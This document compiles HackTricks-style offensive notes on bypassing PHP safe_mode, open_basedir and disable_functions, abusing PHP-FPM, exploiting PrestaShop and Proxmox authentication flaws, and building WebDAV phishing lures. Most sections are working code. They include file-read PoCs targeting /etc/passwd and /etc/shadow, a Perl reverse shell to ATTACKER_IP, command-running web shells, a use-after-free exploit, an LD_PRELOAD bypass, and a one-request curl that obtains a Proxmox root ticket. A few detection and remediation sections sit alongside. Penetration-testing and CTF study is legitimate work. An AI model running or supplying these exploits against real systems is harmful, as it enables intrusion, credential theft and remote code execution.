This page documents a legacy but still useful-in-CTFs/local-legacy-installs trick to bypass PHP safe_mode/open_basedir checks using the cURL extension on specific PHP 5.2.x builds. - Affected: PHP 5.2.4 and 5.2.5 with ext/curl enabled. - Impact: Read arbitrary local files despite safe_mode or open_basedir restrictions (no direct code execution). - ID: CVE-2007-4850. The original Bugtraq disclosure provides the historical code context for this technique.

> Source: HackTricks

---

## CTF tips

- When you identify PHP 5.2.4/5.2.5 with ext/curl loaded (look for `cURL support => enabled` in `phpinfo()` and the exact `PHP Version`), this trick usually works even if `allow_url_fopen` is disabled because ext/curl handles `file://` itself. - If direct paths are blocked, try relative traversal after the NUL, e.g. `file://x\x00../../../../etc/passwd`. The traversal is resolved by libcurl, not by the open_basedir guard. - You can wrap the payload in a single HTTP request body to trigger the LFI through vulnerable server-side code that mirrors user-controlled URLs into `curl_exec()` (common in legacy SSRF-like endpoints).

> Source: HackTricks

---

## Constraints and fixes

- Fixed in later 5.2.x (e.g., distro builds patched to 5.2.6) by correcting the parsing/validation in ext/curl. - Only affects very old PHP deployments; safe_mode was removed in PHP 5.4 and modern builds do not exhibit this behavior.

> Source: HackTricks

---

## More explicit PoC (arbitrary file read)

```php
<?php // Preconditions (legacy): PHP 5.2.4/5.2.5, safe_mode or open_basedir enabled, ext/curl loaded $target = '/etc/passwd'; // change to the file you want to read $ch = curl_init(); // The trick is the NUL byte (\x00). Prefix can be any string; checks are confused and the file after the NUL is read. curl_setopt($ch, CURLOPT_URL, 'file://prefix'.chr(0).$target); curl_setopt($ch, CURLOPT_RETURNTRANSFER, true); $resp = curl_exec($ch); $err = curl_error($ch); curl_close($ch); if ($resp !== false) { echo $resp; // should contain the target file } else { echo "cURL error: $err\n"; } ?>
```

Notes: - Use double quotes or chr(0) to inject a real NUL byte. Percent-encoding (%00) will not work reliably. - This is a file read primitive. Combine with other primitives (log poisoning, session file inclusion, etc.) for further escalation when possible.

> Source: HackTricks

---

## One-liner PoC

If safe_mode or open_basedir are active and cURL is enabled, the following will return the contents of the current script:

```php
var_dump(curl_exec(curl_init("file://safe_mode_bypass\x00".__FILE__)));
```

> Source: HackTricks

---

## Related historical cURL-based bypasses

- CVE-2006-2563 (PHP 4.4.2/5.1.4): libcurl wrappers allowed `file://` access with embedded NULs to bypass open_basedir; fixed before 5.2.x. - PHP bugs #30609/#36223 tracked early cURL open_basedir issues using `file://` without canonicalization. Any check before the NUL byte or without `realpath`-style resolution is prone to the same truncation.

> Source: HackTricks

---

## Why this works (short)

The vulnerability lies in how PHP 5.2.4/5.2.5 performed safe_mode/open_basedir checks for file:// URLs in ext/curl. The check parsed the URL and validated a path component, but due to NUL-byte handling it validated a different string than the one actually used by libcurl. In practice, the validator could approve the path after the NUL while libcurl used the part before the NUL as the URL container, enabling a bypass that results in reading the file placed after the NUL byte. See the original analysis and the affected macro in curl/interface.c for details.

> Source: HackTricks

---

## PHP 7.0–7.4 (\*nix only)

This historical PoC abuses a use-after-free condition involving exception backtraces to replace an internal function handler with `system`. It targets Unix-like PHP 7.0–7.4 builds available when the exploit was published; memory layout, build options, and later package patches can affect reliability. The original source and preserved technical comments follow. ```php <?php # PHP 7.0-7.4 disable_functions bypass PoC (*nix only) # # Bug: https://bugs.php.net/bug.php?id=76047 # debug_backtrace() returns a reference to a variable # that has been destroyed, causing a UAF vulnerability. # # This exploit should work on all PHP 7.0-7.4 versions # released as of 30/01/2020. # # Author: https://github.com/mm0r1 pwn("uname -a"); function pwn($cmd) { global $abc, $helper, $backtrace; class Vuln { public $a; public function __destruct() { global $backtrace; unset($this->a); $backtrace = (new Exception)->getTrace(); # ;) if(!isset($backtrace[1]['args'])) { # PHP >= 7.4 $backtrace = debug_backtrace(); } } } class Helper { public $a, $b, $c, $d; } function str2ptr(&$str, $p = 0, $s = 8) { $address = 0; for($j = $s-1; $j >= 0; $j--) { $address <<= 8; $address |= ord($str[$p+$j]); } return …
```

> Source: HackTricks

---

## CGI

Static pages and assets are commonly stored in a public directory such as `/home/user/public_html`. **When a browser requests static content, the server resolves and sends the requested file.** With classic **CGI**, the server maps configured scripts—often under a `cgi-bin` directory—to executable programs instead of returning their source. The server passes request metadata and input to the program; after processing, the program returns output that the server forwards to the HTTP client. For example, when the CGI script [http://mysitename.com/**cgi-bin/file.pl**](http://mysitename.com/**cgi-bin/file.pl**) is accessed, the server will run the appropriate Perl application through CGI. The data generated from script execution will be sent by the application to the web server. The server, on the other hand, will transfer data to the browser. If the server did not have CGI, the browser would have displayed the **.pl** file code itself. (explanation from [here](https://help.superhosting.bg/en/cgi-common-gateway-interface-fastcgi.html))

> Source: HackTricks

---

## FastCGI

[FastCGI](https://en.wikipedia.org/wiki/FastCGI) preserves CGI's request/response role while keeping application processes alive across requests instead of starting a new process for each request. Open Market introduced **FastCGI** to address the process-creation and scalability costs of traditional CGI.

> Source: HackTricks

---

## PHP-FPM

**PHP-FPM** is PHP's FastCGI Process Manager. A master process manages pools of workers, while a web server sends PHP-script requests to the service over FastCGI. A pool can listen on a TCP address or a Unix socket. PHP-FPM commonly runs on the same host as the web server, especially when using a Unix socket, but a TCP listener can be on another host. An available worker executes the selected PHP script, returns the result to the web server, and becomes available for another request.

> Source: HackTricks

---

## disable_functions bypass

Direct access to a PHP-FPM listener can inject FastCGI parameters, select executable scripts, and sometimes load attacker-controlled PHP configuration or extensions. Request-level `PHP_VALUE` can relax some settings, but it does **not** reliably unset `disable_functions`; the techniques below distinguish those cases.

> Source: HackTricks

---

## PHP exploit

> [!CAUTION] > I'm not sure if this is working in modern versions because I tried once and I couldn't execute anything. Actually I managed to see that `phpinfo()` from FastCGI execution indicated that `disable_functions` was empty, but PHP (somehow) was still preventing me from executing any previously disabled function. Please, if you have more information about this contact me via \[**PEASS & HackTricks telegram group here**]\([**https://t.me/peass**](https://t.me/peass)), or twitter \[**@carlospolopm**]\([**https://twitter.com/hacktricks_live**](https://twitter.com/hacktricks_live))**.** Code from [here](https://balsn.tw/ctf_writeup/20190323-0ctf_tctf2019quals/#wallbreaker-easy). ```php <?php /** * Note : Code is released under the GNU LGPL * * Please do not change the header of this file * * This library is free software; you can redistribute it and/or modify it under the terms of the GNU * Lesser General Public License as published by the Free Software Foundation; either version 2 of * the License, or (at your option) any later version. * * This library is distributed in the hope that it will be useful, but WITHOUT ANY WARRANTY; * without even the implied warranty of …
```

> Source: HackTricks

---

## Practical reality check

Before trying any of the payloads below, keep these points in mind: - You usually need a way to **speak raw FastCGI** to PHP-FPM: direct access to `127.0.0.1:9000`, a readable/writable Unix socket such as `/var/run/php/php-fpm.sock`, an SSRF primitive that supports `gopher://`, or a proxy misconfiguration that lets you reach the backend. - A normal HTTP request to the application is **not enough by itself**. The interesting knobs here are FastCGI parameters such as `PHP_VALUE` and `PHP_ADMIN_VALUE`. - You still need a valid `SCRIPT_FILENAME` that the target pool can execute. If you first need to enumerate a reachable FastCGI listener or build raw FastCGI requests, check:

> Source: HackTricks

---

## Via Gopherus

> [!CAUTION] > Use Gopherus here mainly to reach the FastCGI listener and inject FastCGI parameters. Do **not** expect `PHP_VALUE` with `disable_functions =` to reliably re-enable disabled functions in modern PHP-FPM. Using [Gopherus](https://github.com/tarunkant/Gopherus), you can generate a request for a reachable FastCGI listener. Command execution still depends on a usable script, directives, and an available execution primitive: .png>) Decode the URL-encoded FastCGI bytes and Base64-encode the raw result—for example, with CyberChef's `URL Decode` followed by `To Base64`. Paste that Base64 into the following PHP sender: ```php <?php $fp = fsockopen("unix:///var/run/php/php7.0-fpm.sock", -1, $errno, $errstr, 30); …
```

> Source: HackTricks

---

## [**FuckFastCGI**](https://github.com/w181496/FuckFastcgi)

This PHP script speaks FastCGI and can bypass `open_basedir` or achieve code execution despite `disable_functions` by loading a malicious extension when its prerequisites are met.\ The original is at [w181496/FuckFastcgi](https://github.com/w181496/FuckFastcgi), with a modified version at [BorelEnzo/FuckFastcgi](https://github.com/BorelEnzo/FuckFastcgi). You will find that the exploit is very similar to the previous code, but instead of trying to bypass `disable_functions` using `PHP_VALUE`, it tries to **load an external PHP module** using `extension_dir` and `extension` inside `PHP_ADMIN_VALUE`. That is the important distinction: if you can directly talk to PHP-FPM, forcing it to load an attacker-controlled extension is usually the path that turns FastCGI access into real code execution even when `system`, `exec`, `shell_exec`, and friends remain disabled.\ **NOTE1**: You probably will need to **recompile** the extension with the **same PHP version/build that the server** is using (you can check it inside the output of phpinfo): .png>)eferences)</sup>\ **NOTE1**: You probably will need to **recompile** the extension with the **same PHP version/build that the server** is using …

> Source: HackTricks

---

## PHP &lt;= 5.2.9 Safe Mode Bypass on Windows

This is a historical proof of concept for a Windows-specific `safe_mode` bypass reported against PHP 5.2.9 and earlier. Prefixing a command with a backslash could confuse the old safe-mode command-path construction and still leave Windows with an executable command. PHP tracked the flaw as bug #45997 and fixed it in the PHP 5.2.10 code line. This is **not** a generic `disable_functions` bypass. PHP removed `safe_mode` in version 5.4.0, and all affected PHP releases are obsolete. Keep the example only for legacy research environments. > [!WARNING] > The proof of concept executes the `cmd` request parameter as an operating-system command. Run it only in an isolated, disposable lab.

> Source: HackTricks

---

## File-backed web PoC

The following Abysssec variant creates a batch file, starts it through the same leading-backslash primitive, and reads redirected output from disk.

```php
<?php // Historical Abysssec proof of concept; use only in an isolated legacy lab. $cmd = isset($_REQUEST['cmd']) ? $_REQUEST['cmd'] : ''; if ($cmd !== '') { $batch = fopen('cmd.bat', 'w'); fwrite($batch, $cmd . '>abysssec.txt 2>&1' . "\r\n"); fwrite($batch, 'exit' . "\r\n"); fclose($batch); exec('\start cmd.bat'); $output = file_exists('abysssec.txt') ? file_get_contents('abysssec.txt') : ''; echo '<h1>PHP &lt;= 5.2.9 safe-mode bypass</h1>'; echo '<textarea rows="20" cols="60">'; echo htmlspecialchars($output, ENT_QUOTES, 'UTF-8'); echo '</textarea>'; } ?> <form method="post"> <input type="text" name="cmd"> <input type="submit" value="Run command"> </form>
```

The PHP proof of concept creates this batch file dynamically. For a standalone lab test, its equivalent contents are:

```batch
dir > abysssec.txt 2>&1 exit
```

> Source: HackTricks

---

## Minimal verification

The original PHP report used `ping`. Point it at loopback and request one packet for a self-contained check from a Windows command prompt in a disposable PHP 5.2 lab:

```batch
php -n -d safe_mode=on -d safe_mode_exec_dir= -r "exec('\ping -n 1 127.0.0.1', $out, $rc); var_dump($rc, $out);"
```

On an affected build, the leading-backslash form executes under the current PHP/web-server identity. On PHP 5.2.10, it should fail with the new invalid-path warning. An empty result on an old build is not automatically proof of patching: first check `disable_functions`, `safe_mode_exec_dir`, `PATH`, and the service account's process-creation permissions.

> Source: HackTricks

---

## Preconditions and triage

The primitive is narrowly scoped; check the environment before trying the file-backed PoC: - The target must be a **Windows** PHP build from the affected legacy line (PHP **5.2.9 or earlier**). - `safe_mode` must be enabled. The known primitive assumes `safe_mode_exec_dir` is empty or otherwise does not rewrite the command into a valid allowed executable. - At least one affected entry point—`exec()`, `system()`, or `passthru()`—must still be callable. If `exec` is also present in `disable_functions`, the PoC below cannot reach the vulnerable logic. - The attacker must already be able to execute PHP. The batch-file variant additionally needs a writable current directory, and the child process only receives the web-server account's Windows permissions. A compact PHP 5.2-compatible preflight is:

```php
<?php var_dump(PHP_OS, PHP_VERSION); var_dump(ini_get('safe_mode'), ini_get('safe_mode_exec_dir')); var_dump(ini_get('disable_functions')); ?>
```

> Source: HackTricks

---

## Why the leading backslash works

In the vulnerable `php_exec()` path, PHP split the executable from its arguments, rejected `..`, found the last platform directory separator, and then combined that suffix with `safe_mode_exec_dir`. If the command began with `\`, the separator pointer was the start of the string; with an empty execution directory, the command therefore reached the Windows process launcher as `\command`. The PHP 5.2.10 fix explicitly rejects this case when the first byte is a backslash and returns `Invalid absolute path.` instead. The shared code path explains why the primary report names `exec()`, `system()`, and `passthru()`. Do not automatically extend the claim to every process API.

> Source: HackTricks

---

## 2024+ Abuse: Loading `perl.so` via PHP-CGI Argument Injection (CVE-2024-4577)

On vulnerable Windows installations that expose **PHP-CGI**, CVE-2024-4577 can convert a soft hyphen to a command-line hyphen under affected Windows best-fit locales, allowing injected `-d` options. If—and only if—the attacker already has an ABI-, architecture-, and thread-safety-compatible Windows Perl extension DLL, this can load it even when `dl()` is disabled and `php.ini` is read-only. * Build or upload a compatible Windows extension DLL (for example, `C:\xampp\htdocs\temp\php_perl.dll`). PECL does not provide a current drop-in DLL, making this prerequisite uncommon. * Send a single HTTP request that injects `-d extension=C:\\xampp\\htdocs\\temp\\perl.dll` and, in the same request body, a Perl-backed payload:

```http
POST /?%ADd+extension=C:\\xampp\\htdocs\\temp\\php_perl.dll+%ADd+auto_prepend_file%3dphp://input HTTP/1.1 Host: victim Content-Type: application/x-www-form-urlencoded Content-Length: 120 <?php $p=new perl(); $p->eval("system('whoami && hostname')"); ?>
```

If the DLL loads, the PHP worker embeds Perl before evaluating the request body, exposing the same out-of-policy Perl primitives. The initial fix shipped in PHP 8.1.29/8.2.20/8.3.8, and a later bypass was …

> Source: HackTricks

---

## PHP Perl Extension Safe_mode Bypass Exploit — Background

The issue tracked as **CVE-2007-4596** comes from the legacy `perl` PHP extension, which embeds a Perl interpreter without enforcing PHP's `safe_mode` restrictions. Perl evaluation also operates outside controls such as PHP's `disable_functions` and `open_basedir`, so a loaded extension can expose command and filesystem primitives that PHP attempted to restrict. `safe_mode` disappeared in PHP 5.4; this technique is relevant primarily to old shared-hosting installations and deliberately vulnerable labs.

> Source: HackTricks

---

## Building a Testable Environment in 2025

- Fetch `perl-1.0.1` from PECL, compile it for the PHP branch you plan to attack, and load it globally (`php.ini`) or via `dl()` (if permitted). - Legacy Debian-based lab recipe (requires an archive or third-party repository that still provides PHP 5.6 packages):

```bash
sudo apt install php5.6 php5.6-dev php-pear build-essential sudo pecl install perl-1.0.1 echo "extension=perl.so" | sudo tee /etc/php/5.6/mods-available/perl.ini sudo phpenmod perl && sudo systemctl restart apache2
```

- During an authorized test, confirm availability with `var_dump(extension_loaded('perl'));` or `print_r(get_loaded_extensions());`. If absent, search for a correctly built `perl.so` and writable **system-level** PHP configuration. The `extension` directive is `php.ini`-only and cannot be set in `.user.ini`. - Because the interpreter lives inside the PHP worker, Perl code does not need `/usr/bin/perl` or PHP process-launching functions. Operating-system permissions, mandatory access controls, and network-egress filtering still apply.

> Source: HackTricks

---

## On-host build chain with shell and compiler access

If `phpize`, a compiler toolchain, Perl development headers, and shell execution are available, you can build a matching `perl.so` on the host:

```bash
# grab the tarball from PECL wget https://pecl.php.net/get/perl-1.0.1.tgz tar xvf perl-1.0.1.tgz && cd perl-1.0.1 phpize ./configure --with-perl=/usr/bin/perl --with-php-config="$(command -v php-config)" make -j$(nproc) cp modules/perl.so /tmp/perl.so # loading requires a writable php.ini/scanned system INI or control of CGI arguments/service config
```

The module must match PHP's API, architecture, thread-safety mode, and linked Perl ABI. `open_basedir` is not a substitute for controlling extension loading, but an attacker still needs a configuration or process-start primitive that accepts `extension=`. The compilation flow mirrors the PHP manual for building PECL extensions.

> Source: HackTricks

---

## Compatibility and Packaging Status

- The last PECL release (`perl-1.0.1`, 2013) declares PHP 5.0 or newer, but the package is unmaintained and its source targets the PHP 5-era Zend API. PHP 7/8 generally require an unofficial port and an exact ABI build; the version string alone does not establish compatibility. - PECL is being superseded by PIE, but legacy stacks still ship PECL/PEAR. Treat the flow below as a PHP 5 lab recipe unless a target already contains a compatible extension.

> Source: HackTricks

---

## Reverse shell over TCP

The embedded interpreter can load `IO::Socket` even if `/usr/bin/perl` is blocked. This provides a basic interactive shell over pipes, not a fully allocated terminal/PTY:

```php
$perl = new perl(); $payload = <<<'PL' use IO::Socket::INET; my $c = IO::Socket::INET->new(PeerHost=>'ATTACKER_IP',PeerPort=>4444,Proto=>'tcp'); open STDIN, '<&', $c; open STDOUT, '>&', $c; open STDERR, '>&', $c; exec('/bin/sh -i'); PL; $perl->eval($payload);
```

> Source: HackTricks

---

## File-System Escape Even with `open_basedir`

Perl ignores PHP’s `open_basedir`, so you can read arbitrary files:

```php
$perl = new perl(); $perl->eval('open(F,"/etc/shadow") || die $!; print while <F>; close F;');
```

Pipe the output through `IO::Socket::INET` or `Net::HTTP` to exfiltrate data without touching PHP-managed descriptors.

> Source: HackTricks

---

## Inline native helper compilation

If `Inline::C`, a compiler, writable build directories, and headers exist, Perl can compile native helpers without PHP's `ffi` or `pcntl`. This does **not** inherently escalate privileges: `setuid(0)` succeeds only if the worker already has that privilege or a separate local privilege-escalation condition exists.

```php
$perl = new perl(); $perl->eval(<<<'PL' use Inline C => 'DATA'; print escalate(); __DATA__ __C__ char* escalate(){ setuid(0); system("/bin/bash -c 'id; cat /root/flag'"); return ""; } PL );
```

> Source: HackTricks

---

## Living-off-the-Land Enumeration

Treat embedded Perl as a living-off-the-land interpreter. For example, DBI can enumerate data sources exposed by an installed MySQL driver even if PHP's `mysqli` extension is missing:

```php
$perl = new perl(); $perl->eval('use DBI; @dbs = DBI->data_sources("mysql"); print join("\n", @dbs);');
```

> Source: HackTricks

---

## Original PoC (NetJackal)

The original NetJackal PoC remains useful for confirming that the legacy extension responds to `eval`:

```php
<?php if(!extension_loaded('perl'))die('perl extension is not loaded'); if(!isset($_GET))$_GET=&$HTTP_GET_VARS; if(empty($_GET['cmd']))$_GET['cmd']=(strtoupper(substr(PHP_OS,0,3))=='WIN')?'dir':'ls'; $perl=new perl(); echo "<textarea rows='25' cols='75'>"; $perl->eval("system('".$_GET['cmd']."')"); echo "&lt;/textarea&gt;"; $_GET['cmd']=htmlspecialchars($_GET['cmd']); echo "<form>CMD: <input type=text name=cmd value='".$_GET['cmd']."' size=25></form>"; ?>
```

> Source: HackTricks

---

## Legacy PHP `safe_mode` bypass via `proc_open` and a custom environment

This historical Linux technique uses the environment argument of `proc_open()` to set `LD_PRELOAD` for a child process. The preloaded shared library hooks a function invoked during process startup and runs a command outside PHP's former `safe_mode` restrictions. It requires a writable directory, an enabled `proc_open()`, and a shared library compiled for the target platform. The fifth argument to `proc_open()` supplies the child process's environment. PHP removed `safe_mode` in version 5.4, so treat this as a legacy technique rather than a general `disable_functions` bypass. The PHP portion of the original proof of concept writes the requested command to `.comm`, starts a child with the malicious library preloaded, and then reads the captured output: ```php <?php $path = "/var/www"; // Change to a writable path. $commandFile = fopen($path . "/.comm", "w"); fputs($commandFile, $_GET["c"]); fclose($commandFile); $descriptorSpec = [ 0 => ["pipe", "r"], 1 => ["file", $path . "/output.txt", "w"], 2 => ["file", $path . "/errors.txt", "a"], ]; $environment = ["LD_PRELOAD" => $path . "/a.so"]; $process = proc_open("id > /tmp/a", $descriptorSpec, $pipes, ".", $environment); sleep(1); …
```

> Source: HackTricks

---

## Fileless helper handoff

A practical post-exploitation follow-on is to keep the native payload fileless: `memfd_create("php-helper", 0)` -> `dup2(fd, 197)` -> write helper ELF -> `execveat(197, "", argv, NULL, AT_EMPTY_PATH)`. Leaving the memfd without close-on-exec preserves fd `197` across later `execve` transitions, so both the unprivileged launcher and any later privileged stub can re-enter the same in-memory helper without writing an executable to disk.

> Source: HackTricks

---

## Modern variant: engine-memory bug to native code

A stronger pattern is to first turn constrained PHP execution into an arbitrary-read primitive inside the PHP process itself. In the wp2root chain this is done with a legacy `Serializable` recursion UAF: inner and outer `unserialize()` operations share one reference table, a property-table resize frees buckets still referenced by the outer parser, and sprayed strings turn those stale references into attacker-controlled fake `zval` data. Reinterpreting the forged `zval` as a string yields arbitrary process-memory reads. For application-level gadget chains, see [PHP - Deserialization + Autoload Classes](../../../../pentesting-web/deserialization/php-deserialization-+-autoload-classes.md). Once arbitrary read exists, `disable_functions` stops being a boundary: the PHP-visible `system()` name may be gone, but the native handler is still resident in the worker and can be recovered from live memory and called directly. This is useful after any bug that grants PHP code execution, not only WordPress.

> Source: HackTricks

---

## Root follow-on and hunting

After native execution, any local privilege escalation can be chained in. One public path keeps the helper in the memfd and uses [Copy Fail](../../../../linux-hardening/main-system-information/kernel-lpe-cves/copy-fail-af_alg-splice-page-cache-overwrite-cve-2026-31431.md) to replace the page-cached image of `/usr/bin/su`; executing `su` then runs attacker code as root while the on-disk binary remains unchanged. Useful detection points are web/PHP workers opening `/proc/self/mem`, `memfd_create`, `dup2` pinning a high FD such as `197`, `execveat(..., AT_EMPTY_PATH)`, and unexpected execution of setuid binaries from a web worker context.

> Source: HackTricks

---

## Self-resolving ROP from live PHP

Instead of relying on fixed offsets, leak any code pointer inside the loaded PHP image, walk backwards to the ELF base, parse the in-memory image, and resolve gadgets/functions dynamically. In the published chain, fake HashTable or array-destruction metadata is used as the control-transfer point: when PHP frees the forged array, cleanup pivots the stack to attacker data, runs a ROP chain, marks a payload buffer executable, and jumps into a PIC launcher. This adapts to ASLR and differing PHP builds. For generic ROP mechanics, see [ROP & JOP](../../../../binary-exploitation/rop-return-oriented-programing/README.md).

> Source: HackTricks

---

## PHP 5.2.4 ionCube Extension File-Read Bypass

This historical proof of concept, credited to shinnai, targeted PHP 5.2.4 with ionCube Loader 6.5 on Windows. Even when `readfile` and `ioncube_read_file` were listed in `disable_functions`, the extension's file-reading function could be used to retrieve files outside the intended restriction. The original report was tested with `ioncube_loader_win_5.2.dll`; do not generalize the result to other PHP or ionCube versions without verification. The impact is an arbitrary file read in the PHP process context, which can expose PHP source, configuration files, or stored credentials. The original advisory also highlighted the extension's `ioncube_write_file` function as an additional surface, although this proof of concept demonstrates only the read primitive. ```php <?php /* * PHP 5.2.4 / ionCube Loader 6.5 historical proof of concept. * Original author: shinnai * Original environment: Windows XP Professional SP2, CLI and Apache. * php.ini: * safe_mode = On * disable_functions = ioncube_read_file, readfile */ if (!extension_loaded('ionCube Loader')) { die('ionCube Loader extension required!'); } $path = str_repeat('..\\', 20); // Baseline call expected to be blocked by disable_functions. …
```

> Source: HackTricks

---

## PHP 5.x Shellshock Command Execution

This historical technique relies on CVE-2014-6271 (Shellshock): vulnerable Bash versions execute commands appended to an exported function definition. The PHP proof of concept sets such an environment variable and invokes `mail()`, which may cause the local mail transport to start a vulnerable Bash process. It works only when all of the required conditions are present, including a vulnerable Bash, `/bin/sh` resolving to Bash, a usable `mail()` path, and the relevant PHP functions not being disabled. It should therefore be treated as a legacy, environment-specific check. On historical `safe_mode` configurations, PHP commonly allowed users to change only environment variables whose names began with the configured `safe_mode_allowed_env_vars` prefixes; the default prefix was `PHP_`. The proof of concept therefore uses the name `PHP_LOL` for the exported function payload. ```php <?php echo "Disabled functions: " . ini_get('disable_functions') . "\n"; function shellshock($cmd) { // Execute a command through CVE-2014-6271 when the environment is vulnerable. if (strstr(readlink('/bin/sh'), 'bash') === false) { return 'Not vulnerable: /bin/sh is not Bash'; } $tmp = tempnam('.', 'data'); …
```

> Source: HackTricks

---

## From XSS to RCE

PrestaXSRF automates cross-site request forgery chains that turn an existing back-office XSS into higher-impact actions on PrestaShop 1.7.x and 8.x. Its `PSUploadModule()` workflow causes an authenticated administrator's browser to upload a malicious module, resulting in persistent code execution.

> Source: HackTricks

---

## ps_checkout ExpressCheckout silent login account takeover (CVE-2025-61922)

Missing identity validation in the `ps_checkout` Express Checkout flow allows an unauthenticated attacker to switch the current storefront session to a customer account by supplying that customer's email address. Affected releases are `>= 1.3.0, < 4.4.1` and `>= 5.0.0, < 5.0.5`; versions 4.4.1 and 5.0.5 contain the fix. - **Unauthenticated endpoint:** `POST /module/ps_checkout/ExpressCheckout`. - **Flow:** `ExpressCheckout.php` accepts attacker JSON, only checks `orderID`, builds `ExpressCheckoutRequest` and calls `ExpressCheckoutAction::execute()`. - **Authentication bug:** In vulnerable versions, `ExpressCheckoutAction` calls `CustomerAuthenticationAction::execute()` when no customer is logged in. The vulnerable flow effectively performs `customerExists(<payer_email>)` followed by `context->updateCustomer(new Customer($id))`, updating the customer context without verifying a password or token. - **Attacker-controlled email field:** `order.payer.email_address` inside the JSON payload is read by `ExpressCheckoutRequest::getPayerEmail()`.

> Source: HackTricks

---

## Proxmox VE

Proxmox VE exposes its HTTPS management interface and API through **`pveproxy`**, normally on TCP **8006**. Treat this as a high-value management plane: the ticket endpoint returns signed API sessions, and state-changing API calls also require the associated CSRF prevention token.

```bash
nmap -Pn -sV -p8006 <target> curl -skI https://<target>:8006/
```

> Source: HackTricks

---

## Detection

Hunt in `pveproxy` access logs and syslog for `POST /api2/json/access/ticket` requests carrying `tfa-challenge`. Prioritize HTTP 200 ticket creation from unexpected sources, successful `root@pam` authentication without the expected preceding flow, and follow-on terminal, permissions, VM, storage, backup, migration, networking, or power-management API requests. On patched hosts, bursts of HTTP 401 responses to the same endpoint can indicate attempted exploitation, but normal failed logins and broken clients remain false positives.

> Source: HackTricks

---

## Remediation

Upgrade to a supported release with `libpve-access-control >= 8.0.4`. For an affected EOL installation that cannot be upgraded immediately, Proxmox's stop-gap inserts challenge verification before the vulnerable second-factor branch; verify that the file contains three matching calls and then reload both services.

```bash
sed -i.bck 's/^\t# This is the 2nd factor, use the password for the OTP response.$/\tverify_ticket($tfa_challenge, 0, $username);\n\t# This is the 2nd factor, use the password for the OTP response./' /usr/share/perl5/PVE/AccessControl.pm grep -n 'verify_ticket($tfa_challenge, 0, $username)' /usr/share/perl5/PVE/AccessControl.pm | wc -l systemctl reload-or-restart pvedaemon pveproxy
```

Reduce exposure independently of patching: restrict TCP 8006 to trusted administration networks. A localhost-only deployment can set `LISTEN_IP="127.0.0.1"` in `/etc/default/pveproxy`, restart `pveproxy`, and provide access through a VPN or SSH tunnel.

> Source: HackTricks

---

## TFA state confusion to a full API ticket

CVE-2023-54391 (PSA-2026-00043-1) affects `libpve-access-control >= 7.0-7 and < 8.0.4`. A client-controlled `tfa-challenge` parameter can place `POST /api2/json/access/ticket` directly into the second-factor path, so an unauthenticated request may obtain a full session as any enabled user without configured login TFA; default installations normally include `root@pam` in that set. A minimal authorized test is one request; `password` can be arbitrary and `tfa-challenge` only needs to be non-empty. ```bash curl -sk -X POST 'https://<target>:8006/api2/json/access/ticket' \ -H 'Content-Type: application/x-www-form-urlencoded' \ --data 'username=root@pam&password=x&tfa-challenge=1' ``` A vulnerable host returns HTTP 200 with `data.username`, a signed `data.ticket`, `data.CSRFPreventionToken`, and the selected user's capability map. Patched versions reject the forged challenge with HTTP 401. The returned credential is a normal session rather than an intermediate TFA ticket, so it is immediately usable against privileged API operations. ```bash BASE='https://<target>:8006' RESP="$(curl -sk -X POST "$BASE/api2/json/access/ticket" \ --data 'username=root@pam&password=x&tfa-challenge=1')" …
```

> Source: HackTricks

---

## Version verification

Check the installed package rather than inferring exposure only from the overall PVE release, because package and platform versions correlate loosely.

```bash
dpkg-query -W -f '${Version}\n' libpve-access-control # or pveversion -v
```

The package, configuration, and network boundaries are: - **Vulnerable:** `libpve-access-control >= 7.0-7 and < 8.0.4`. - **Fixed:** `libpve-access-control >= 8.0.4`; supported PVE releases are not affected. - **Configuration boundary:** users with any second factor configured for login do not take the vulnerable no-TFA path. - **Reachability boundary:** exploitation requires access to TCP 8006 directly or through a reverse proxy.

> Source: HackTricks

---

## WebDAV

When an **HTTP server with WebDAV** exposes write-capable collections, an authorized principal may create, copy, move, or delete resources according to the server's access controls. Authentication may use Basic, Digest, NTLM/Kerberos, client certificates, or an application-specific mechanism; Basic is common in labs but is not required by WebDAV. If a writable collection is also mapped to a server-side script engine, an uploaded file may become code execution. Access normally requires **valid credentials**. During an authorized assessment, test the applicable authentication scheme and lockout policy; the [HTTP Basic authentication testing notes](../../generic-hacking/brute-force.md#http-basic-auth) apply only when Basic is actually offered.

> Source: HackTricks

---

## Cadaver

Cadaver is an interactive WebDAV client for manually uploading, moving, copying, and deleting resources.

```
cadaver <IP>
```

> Source: HackTricks

---

## Client-side WebDAV delivery and execution

WebDAV is also useful on the **client side**: Windows can treat a remote WebDAV location as a **working directory**, an **Explorer search location**, or a **document lure** instead of only as a server-side upload target. Common remote path forms are ordinary UNC paths and WebDAV-specific paths such as `\\host@80\share` or `\\host@ssl@443\DavWWWRoot\share`. When Windows resolves them it will usually start the **WebClient** service and generate **`davclnt.dll`** network traffic.

> Source: HackTricks

---

## Detection ideas

- `.url` files containing `WorkingDirectory=\\\\...@80\\`, `@ssl@443`, or `DavWWWRoot` - **WebClient** service start events followed by **`davclnt.dll`** network activity - Trusted Windows binaries spawning children whose **image path** is a **UNC/WebDAV** location - Explorer/browser activity that immediately opens **`search-ms:`** or **`.library-ms`** references to external shares - Remote executables masquerading as documents via **RTLO**, **double extensions**, or **long whitespace padding**

> Source: HackTricks

---

## Internet Shortcut (`.url`) + remote `WorkingDirectory`

An Internet Shortcut can launch a **local signed binary** while forcing its **current working directory** to an attacker-controlled WebDAV share. If that parent process later starts a child **by bare filename** (for example `route.exe` instead of `C:\Windows\System32\route.exe`), Windows may resolve and execute the remote file from WebDAV first. This was highlighted by **CVE-2025-33053**. Patched Windows releases address the documented chain, but the general audit lesson remains: a binary that resolves children or dependencies from an attacker-controlled working directory can become a remote search-path execution gadget.

```ini
[InternetShortcut] URL=C:\Program Files\Internet Explorer\iediagcmd.exe WorkingDirectory=\\attacker@ssl@443\DavWWWRoot\share ShowCommand=7 IconFile=C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe IconIndex=13
```

Abuse notes: - The remote payload must use the **exact** child/dependency name requested by the parent (`route.exe`, `netsh.exe`, `ping.exe`, etc.). - Good candidates are binaries that **run without mandatory arguments** and later call `ShellExecute`/`CreateProcess` with a **bare name**. If the binary uses a **fully qualified path**, …

> Source: HackTricks

---

## `search-ms:` and `.library-ms` WebDAV/UNC lures

Instead of downloading a file directly, a phishing page can make **Explorer** render a remote WebDAV directory as search results:

```text
search-ms:displayname=Search Results in \\attacker@80\Downloads\Docs&query=*.scr&crumb=location:\\attacker@80\Downloads\Docs
```

